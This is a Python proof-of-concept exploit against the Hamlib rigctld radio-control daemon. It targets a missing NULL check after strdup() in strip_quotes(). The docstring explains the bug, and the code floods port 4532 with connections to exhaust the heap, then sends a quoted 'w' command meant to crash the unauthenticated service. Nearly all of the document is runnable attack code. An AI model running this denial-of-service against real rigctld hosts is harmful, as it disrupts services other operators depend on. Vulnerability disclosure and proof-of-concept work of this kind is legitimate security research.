#!/usr/bin/env python3
"""
PoC: Hamlib rigctld - strip_quotes() NULL Pointer Dereference (DoS)
File: tests/rigctl_parse.c, line 502-507

== Vulnerability Description ==

The strip_quotes() function is called for 'w' (send_cmd) and 'b' (send_morse)
commands when the argument begins with a double-quote character. At line 502,
strdup() is called but its return value is never checked for NULL:

    static void strip_quotes(char *s)         // rigctl_parse.c:495
    {
        char *s2;
        char *p;
        if (s[0] != '"') { return; }
        s2 = strdup(&s[1]);                   // line 502 — may return NULL
        p  = strrchr(s2, '"');                // line 503 — UB if s2 == NULL
        if (p) { *p = 0; }
        strcpy(s, s2);                        // line 507 — UB if s2 == NULL
        free(s2);
    }

If strdup() returns NULL (heap exhausted), strrchr(NULL, '"') and strcpy(s, NULL)
are undefined behaviour and typically produce SIGSEGV, crashing rigctld.

Note: strcpy(s, s2) is NOT a buffer overflow — s2 is always a substring of s
and therefore shorter. The only exploitable primitive here is the missing NULL check.

== Attack Surface ==

Any TCP client connecting to rigctld (default port 4532) can reach this code.
No authentication is required in the default rigctld configuration.

== Trigger Conditions ==

The crash requires the process heap to be exhausted at the moment strip_quotes()
calls strdup(). This can be achieved by:
  - Opening many simultaneous connections (each connection allocates thread stacks,
    FILE* buffers, rig state structures, etc.)
  - Sending commands that allocate large internal buffers before the final trigger

== Two-Phase PoC ==

Phase 1 (heap exhaustion): open N connections, each sends a large command response
Phase 2 (trigger):         send 'w\n"<payload>"\n' — reaches strip_quotes(),
                           strdup() returns NULL, process crashes

== Usage ==

  # Show the code path is reachable (no crash):
  python3 poc_rce2_strip_quotes.py --probe

  # Attempt DoS (heap exhaustion + trigger):
  python3 poc_rce2_strip_quotes.py --dos --host 127.0.0.1 --port 4532

WARNING: --dos will crash the rigctld process.
"""

import argparse
import socket
import time
import sys

BANNER = "[strip_quotes DoS PoC] rigctl_parse.c:502"


def make_conn(host: str, port: int, timeout: float = 2.0) -> socket.socket:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    s.connect((host, port))
    return s


def recv_all(s: socket.socket, timeout: float = 0.3) -> bytes:
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except (socket.timeout, ConnectionResetError):
        pass
    return data


def send_quoted_send_cmd(s: socket.socket, payload: bytes) -> bytes:
    """
    Send the 'w' (send_cmd) command with a quoted argument.
    ARG_IN1 | ARG_IN_LINE: rigctld reads the next full line as the argument.
    strip_quotes() is then called on arg1 because it starts with '"'.

    Protocol (interactive mode, no '+' extended protocol):
        w\n          <- command byte for send_cmd
        "<payload>"  <- argument line, quoted → triggers strip_quotes()
    """
    cmd = b"w\n" + b'"' + payload + b'"\n'
    s.sendall(cmd)
    return recv_all(s)


# ---------------------------------------------------------------------------
# Mode 1: probe — confirm code path is reachable without crashing
# ---------------------------------------------------------------------------

def probe(host: str, port: int) -> None:
    print(f"{BANNER}")
    print(f"[*] Probing {host}:{port} — confirming strip_quotes() is reachable")

    try:
        s = make_conn(host, port)
    except ConnectionRefusedError:
        print(f"[!] Could not connect to {host}:{port} — is rigctld running?")
        sys.exit(1)

    # Receive any banner / prompt
    banner = recv_all(s)
    if banner:
        print(f"[*] Banner: {banner[:80]!r}")

    # Send a quoted argument for 'w' (send_cmd)
    # Under normal heap conditions, strdup() succeeds and strip_quotes() runs cleanly.
    response = send_quoted_send_cmd(s, b"hello world")
    print(f"[*] Response to 'w' command: {response[:120]!r}")

    s.close()
    print("[+] Code path confirmed: TCP input → rigctl_parse() → strip_quotes()")
    print("[+] Daemon still running (heap not exhausted — strdup() succeeded)")
    print()
    print("    Vulnerability location : tests/rigctl_parse.c:502")
    print("    Reachable via command  : 'w' (send_cmd) or 'b' (send_morse)")
    print("    Precondition for crash : heap exhaustion at time of strdup() call")


# ---------------------------------------------------------------------------
# Mode 2: dos — exhaust heap then trigger NULL dereference
# ---------------------------------------------------------------------------

def dos(host: str, port: int, num_connections: int) -> None:
    print(f"{BANNER}")
    print(f"[*] DoS against {host}:{port}")
    print(f"[*] Phase 1 — opening {num_connections} connections to exhaust heap...")

    pool = []
    for i in range(num_connections):
        try:
            s = make_conn(host, port, timeout=3.0)
            pool.append(s)
            # Send dump_caps ('1') to force server-side allocation of capability strings
            s.sendall(b"1\n")
            if (i + 1) % 20 == 0:
                print(f"[*]   {i + 1}/{num_connections} connections open")
        except (ConnectionRefusedError, OSError) as exc:
            print(f"[!] Connection {i} failed ({exc}); proceeding with {len(pool)} connections")
            break

    print(f"[*] Pool size: {len(pool)} connections")
    time.sleep(0.5)  # allow server threads to allocate their stacks / buffers

    print("[*] Phase 2 — sending trigger (quoted send_cmd) ...")
    crashed = False
    try:
        trigger = make_conn(host, port, timeout=3.0)
        # Quoted payload — starts with '"', so strip_quotes() will be called.
        # If heap is exhausted, strdup() returns NULL → SIGSEGV in rigctld.
        response = send_quoted_send_cmd(trigger, b"A" * 400)
        print(f"[*] Response received (daemon still alive): {response[:80]!r}")
        trigger.close()
    except (ConnectionRefusedError, ConnectionResetError):
        print("[!] Connection refused or reset — daemon likely crashed (SIGSEGV)")
        crashed = True
    except OSError as exc:
        print(f"[!] OS error: {exc} — daemon may have crashed")
        crashed = True

    # Clean up pool
    for s in pool:
        try:
            s.close()
        except OSError:
            pass

    if crashed:
        print("[+] DoS successful — rigctld process terminated")
        print("    Root cause : strdup() returned NULL at rigctl_parse.c:502")
        print("    Effect     : strrchr(NULL, '\"') → SIGSEGV")
    else:
        print("[-] Daemon survived — heap was not sufficiently exhausted.")
        print("    Try increasing --connections or running on a memory-constrained system.")


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------

def main() -> None:
    parser = argparse.ArgumentParser(
        description="PoC for Hamlib rigctld strip_quotes() NULL dereference (DoS)"
    )
    parser.add_argument("--host", default="127.0.0.1", help="rigctld host (default: 127.0.0.1)")
    parser.add_argument("--port", type=int, default=4532, help="rigctld port (default: 4532)")
    parser.add_argument("--probe", action="store_true",
                        help="Probe: confirm code path is reachable (no crash)")
    parser.add_argument("--dos", action="store_true",
                        help="DoS: exhaust heap then trigger NULL dereference crash")
    parser.add_argument("--connections", type=int, default=200,
                        help="Number of connections for heap exhaustion (default: 200)")
    args = parser.parse_args()

    if not args.probe and not args.dos:
        parser.print_help()
        print()
        print("Examples:")
        print("  python3 poc_rce2_strip_quotes.py --probe")
        print("  python3 poc_rce2_strip_quotes.py --dos --connections 300")
        sys.exit(0)

    if args.probe:
        probe(args.host, args.port)

    if args.dos:
        dos(args.host, args.port, args.connections)


if __name__ == "__main__":
    main()
